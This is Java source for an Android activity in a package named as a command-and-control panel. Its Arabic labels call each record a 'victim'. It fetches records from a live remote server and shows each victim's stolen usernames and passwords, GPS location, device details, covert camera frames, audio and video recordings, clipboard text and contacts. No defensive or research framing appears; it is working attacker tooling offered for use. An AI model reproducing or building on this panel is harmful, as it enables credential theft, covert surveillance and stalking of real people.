package com.panel.c2;

import android.content.Intent;
import android.graphics.BitmapFactory;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class VictimActivity extends AppCompatActivity {
    private static final String SERVER = "https://seh-1.onrender.com";
    private final Handler ui = new Handler(Looper.getMainLooper());
    private String victimId;

    private TextView vTitle, vTime, vCreds, vLoc, vMeta;
    private LinearLayout imagesContainer;
    private LinearLayout rootView;
    private Button mapBtn;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        victimId = getIntent().getStringExtra("id");
        if (victimId == null) { finish(); return; }

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(Color.parseColor("#07070A"));

        rootView = new LinearLayout(this);
        rootView.setOrientation(LinearLayout.VERTICAL);
        rootView.setPadding(44, 56, 44, 80);

        LinearLayout header = new LinearLayout(this);
        header.setOrientation(LinearLayout.HORIZONTAL);
        header.setGravity(Gravity.CENTER_VERTICAL);

        GradientDrawable backBg = new GradientDrawable();
        backBg.setColor(Color.parseColor("#1A1A24"));
        backBg.setCornerRadius(20);

        Button backBtn = new Button(this);
        backBtn.setText("رجوع");
        backBtn.setTextColor(Color.WHITE);
        backBtn.setTextSize(13);
        backBtn.setBackground(backBg);
        backBtn.setPadding(30, 0, 30, 0);
        backBtn.setOnClickListener(v -> finish());
        header.addView(backBtn);

        vTitle = new TextView(this);
        vTitle.setText("  ضحية");
        vTitle.setTextColor(Color.WHITE);
        vTitle.setTextSize(20);
        vTitle.setTypeface(null, Typeface.BOLD);
        vTitle.setLayoutParams(new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1));
        header.addView(vTitle);

        rootView.addView(header);

        vTime = new TextView(this);
        vTime.setTextColor(Color.parseColor("#6C6C7A"));
        vTime.setTextSize(12);
        vTime.setPadding(0, 12, 0, 24);
        rootView.addView(vTime);

        // الصور
        LinearLayout imgCard = makeCard();
        imgCard.addView(makeLabel("الصور"));
        imagesContainer = new LinearLayout(this);
        imagesContainer.setOrientation(LinearLayout.VERTICAL);
        imgCard.addView(imagesContainer);
        rootView.addView(imgCard);

        // الاعتماد
        LinearLayout credsCard = makeCard();
        credsCard.addView(makeLabel("بيانات الاعتماد"));
        vCreds = new TextView(this);
        vCreds.setTextColor(Color.WHITE);
        vCreds.setTextSize(14);
        credsCard.addView(vCreds);
        rootView.addView(credsCard);

        // الموقع
        LinearLayout locCard = makeCard();
        locCard.addView(makeLabel("الموقع"));
        vLoc = new TextView(this);
        vLoc.setTextColor(Color.WHITE);
        vLoc.setTextSize(14);
        locCard.addView(vLoc);

        GradientDrawable mapBg = new GradientDrawable();
        mapBg.setColor(Color.parseColor("#0A84FF"));
        mapBg.setCornerRadius(20);

        mapBtn = new Button(this);
        mapBtn.setText("فتح في الخرائط");
        mapBtn.setBackground(mapBg);
        mapBtn.setTextColor(Color.WHITE);
        mapBtn.setTextSize(13);
        mapBtn.setTypeface(null, Typeface.BOLD);
        mapBtn.setOnClickListener(v -> openMap());
        LinearLayout.LayoutParams mlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        mlp.setMargins(0, 16, 0, 0);
        mapBtn.setLayoutParams(mlp);
        locCard.addView(mapBtn);
        rootView.addView(locCard);

        // معلومات الجهاز
        LinearLayout metaCard = makeCard();
        metaCard.addView(makeLabel("معلومات الجهاز"));
        vMeta = new TextView(this);
        vMeta.setTextColor(Color.WHITE);
        vMeta.setTextSize(13);
        metaCard.addView(vMeta);
        rootView.addView(metaCard);

        scroll.addView(rootView);
        setContentView(scroll);

        load();
    }

    private LinearLayout makeCard() {
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#111116"));
        bg.setCornerRadius(32);
        bg.setStroke(1, Color.parseColor("#1E1E28"));

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(bg);
        card.setPadding(32, 32, 32, 32);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.setMargins(0, 0, 0, 20);
        card.setLayoutParams(lp);
        return card;
    }

    private TextView makeLabel(String text) {
        TextView tv = new TextView(this);
        tv.setText(text);
        tv.setTextColor(Color.parseColor("#0A84FF"));
        tv.setTextSize(14);
        tv.setTypeface(null, Typeface.BOLD);
        tv.setPadding(0, 0, 0, 16);
        return tv;
    }

    private void load() {
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/victim/" + victimId);
                JSONObject v = new JSONObject(resp);
                ui.post(() -> render(v));
            } catch (Exception e) {
                ui.post(() -> vTitle.setText("خطأ في الاتصال"));
            }
        }).start();
    }

    private void render(JSONObject v) {
        try {
            vTitle.setText("  ضحية " + v.getString("id"));

            long created = v.optLong("created", System.currentTimeMillis());
            vTime.setText("التاريخ: " + new SimpleDateFormat("dd/MM HH:mm", Locale.getDefault())
                    .format(new Date(created)));

            JSONArray creds = v.optJSONArray("creds");
            StringBuilder cb = new StringBuilder();
            if (creds != null && creds.length() > 0) {
                for (int i = 0; i < creds.length(); i++) {
                    JSONObject c = creds.getJSONObject(i);
                    cb.append("User: ").append(c.optString("u", "-")).append("\n");
                    cb.append("Pass: ").append(c.optString("p", "-")).append("\n\n");
                }
            } else {
                cb.append("لا توجد بيانات");
            }
            vCreds.setText(cb.toString().trim());

            JSONObject loc = v.optJSONObject("location");
            if (loc != null) {
                vLoc.setText("lat: " + loc.optDouble("lat")
                        + "\nlon: " + loc.optDouble("lon")
                        + "\ndacc: " + loc.optDouble("acc", 0) + "m");
                mapBtn.setVisibility(Button.VISIBLE);
            } else {
                vLoc.setText("لا يوجد موقع");
                mapBtn.setVisibility(Button.GONE);
            }

            JSONArray meta = v.optJSONArray("meta");
            StringBuilder mb = new StringBuilder();
            if (meta != null && meta.length() > 0) {
                JSONObject m = meta.getJSONObject(meta.length() - 1);
                mb.append("UA: ").append(m.optString("ua", "-")).append("\n\n");
                mb.append("Lang: ").append(m.optString("lang", "-")).append("\n");
                mb.append("Screen: ").append(m.optString("screen", "-")).append("\n");
                mb.append("TZ: ").append(m.optString("tz", "-")).append("\n");
                mb.append("Platform: ").append(m.optString("platform", "-"));
            } else {
                mb.append("لا توجد معلومات");
            }
            vMeta.setText(mb.toString());

            // Audio
            if (v.has("audio") && !v.isNull("audio")) {
                JSONObject audio = v.getJSONObject("audio");
                if (audio.has("file")) {
                    LinearLayout audioCard = makeCard();
                    audioCard.addView(makeLabel("تسجيل صوتي"));
                    Button playAudio = new Button(this);
                    playAudio.setText("تشغيل الصوت (" + audio.optInt("duration", 0) + " ثانية)");
                    playAudio.setBackgroundColor(Color.parseColor("#FF6B8B"));
                    playAudio.setTextColor(Color.WHITE);
                    String audioFile = audio.getString("file");
                    playAudio.setOnClickListener(av -> {
                        try {
                            Uri uri = Uri.parse(SERVER + "/audio/" + audioFile);
                            startActivity(new Intent(Intent.ACTION_VIEW, uri));
                        } catch (Exception e) { e.printStackTrace(); }
                    });
                    audioCard.addView(playAudio);
                    rootView.addView(audioCard);
                }
            }

            // Video
            if (v.has("video") && !v.isNull("video")) {
                JSONObject video = v.getJSONObject("video");
                if (video.has("file")) {
                    LinearLayout videoCard = makeCard();
                    videoCard.addView(makeLabel("تسجيل فيديو"));
                    Button playVideo = new Button(this);
                    playVideo.setText("تشغيل الفيديو (" + video.optInt("duration", 0) + " ثانية)");
                    playVideo.setBackgroundColor(Color.parseColor("#E74C3C"));
                    playVideo.setTextColor(Color.WHITE);
                    String videoFile = video.getString("file");
                    playVideo.setOnClickListener(vv -> {
                        try {
                            Uri uri = Uri.parse(SERVER + "/video/" + videoFile);
                            startActivity(new Intent(Intent.ACTION_VIEW, uri));
                        } catch (Exception e) { e.printStackTrace(); }
                    });
                    videoCard.addView(playVideo);
                    rootView.addView(videoCard);
                }
            }

            // Clipboard
            if (v.has("clipboard") && !v.isNull("clipboard")) {
                JSONObject clip = v.getJSONObject("clipboard");
                LinearLayout clipCard = makeCard();
                clipCard.addView(makeLabel("محتوى الحافظة"));
                TextView clipText = new TextView(this);
                clipText.setText(clip.optString("text", "(فارغ)"));
                clipText.setTextColor(Color.WHITE);
                clipText.setTextSize(13);
                clipText.setTextIsSelectable(true);
                clipCard.addView(clipText);
                rootView.addView(clipCard);
            }

            // Contacts
            if (v.has("contacts") && !v.isNull("contacts")) {
                JSONObject contacts = v.getJSONObject("contacts");
                JSONArray list = contacts.optJSONArray("list");
                if (list != null && list.length() > 0) {
                    LinearLayout contactsCard = makeCard();
                    contactsCard.addView(makeLabel("جهات الاتصال (" + list.length() + ")"));
                    StringBuilder ccb = new StringBuilder();
                    for (int i = 0; i < list.length(); i++) {
                        try {
                            JSONObject c = list.getJSONObject(i);
                            JSONArray names = c.optJSONArray("name");
                            JSONArray tels = c.optJSONArray("tel");
                            if (names != null && names.length() > 0) {
                                ccb.append("👤 ").append(names.getString(0));
                                if (tels != null && tels.length() > 0) {
                                    ccb.append(" - ").append(tels.getString(0));
                                }
                                ccb.append("\n");
                            }
                        } catch (Exception e) {}
                    }
                    TextView contactsText = new TextView(this);
                    contactsText.setText(ccb.toString());
                    contactsText.setTextColor(Color.WHITE);
                    contactsText.setTextSize(13);
                    contactsCard.addView(contactsText);
                    rootView.addView(contactsCard);
                }
            }

            // Frames
            imagesContainer.removeAllViews();
            JSONArray frames = v.optJSONArray("frames");
            if (frames == null || frames.length() == 0) {
                TextView noImgs = new TextView(this);
                noImgs.setText("لا توجد صور");
                noImgs.setTextColor(Color.parseColor("#6C6C7A"));
                noImgs.setTextSize(13);
                imagesContainer.addView(noImgs);
                return;
            }

            for (int i = frames.length() - 1; i >= 0; i -= 2) {
                LinearLayout row = new LinearLayout(this);
                row.setOrientation(LinearLayout.HORIZONTAL);
                LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
                rlp.setMargins(0, 0, 0, 8);
                row.setLayoutParams(rlp);

                if (i >= 0) {
                    JSONObject f1 = frames.getJSONObject(i);
                    row.addView(makeImageBox(f1));
                }
                if (i - 1 >= 0) {
                    JSONObject f2 = frames.getJSONObject(i - 1);
                    row.addView(makeImageBox(f2));
                }
                imagesContainer.addView(row);
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private LinearLayout makeImageBox(JSONObject frame) {
        String file = frame.optString("file", "");
        String facing = frame.optString("facing", "front");
        long ts = frame.optLong("ts", 0);

        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1);
        lp.setMargins(4, 0, 4, 0);
        box.setLayoutParams(lp);

        TextView lbl = new TextView(this);
        lbl.setText((facing.equals("front") ? "أمامية" : "خلفية")
                + " - " + new SimpleDateFormat("HH:mm:ss", Locale.getDefault())
                .format(new Date(ts)));
        lbl.setTextColor(Color.parseColor("#6C6C7A"));
        lbl.setTextSize(10);
        lbl.setPadding(0, 0, 0, 4);
        box.addView(lbl);

        ImageView iv = new ImageView(this);
        iv.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 400));
        iv.setScaleType(ImageView.ScaleType.CENTER_CROP);
        iv.setBackgroundColor(Color.parseColor("#000000"));
        box.addView(iv);

        new Thread(() -> {
            try {
                byte[] data = httpGetBytes(SERVER + "/frame/" + file);
                ui.post(() -> iv.setImageBitmap(
                        BitmapFactory.decodeByteArray(data, 0, data.length)));
            } catch (Exception e) {
                e.printStackTrace();
            }
        }).start();

        return box;
    }

    private void openMap() {
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/victim/" + victimId);
                JSONObject v = new JSONObject(resp);
                JSONObject loc = v.optJSONObject("location");
                if (loc == null) return;
                double lat = loc.optDouble("lat");
                double lon = loc.optDouble("lon");
                ui.post(() -> {
                    Uri uri = Uri.parse("geo:" + lat + "," + lon + "?q=" + lat + "," + lon);
                    startActivity(new Intent(Intent.ACTION_VIEW, uri));
                });
            } catch (Exception e) {
                e.printStackTrace();
            }
        }).start();
    }

    private String httpGet(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setRequestMethod("GET");
        c.setConnectTimeout(10000);
        c.setReadTimeout(10000);
        java.io.BufferedReader r = new java.io.BufferedReader(
                new java.io.InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }

    private byte[] httpGetBytes(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setConnectTimeout(10000);
        c.setReadTimeout(10000);
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        InputStream in = c.getInputStream();
        byte[] buf = new byte[4096];
        int n;
        while ((n = in.read(buf)) > 0) b.write(buf, 0, n);
        in.close();
        return b.toByteArray();
    }
}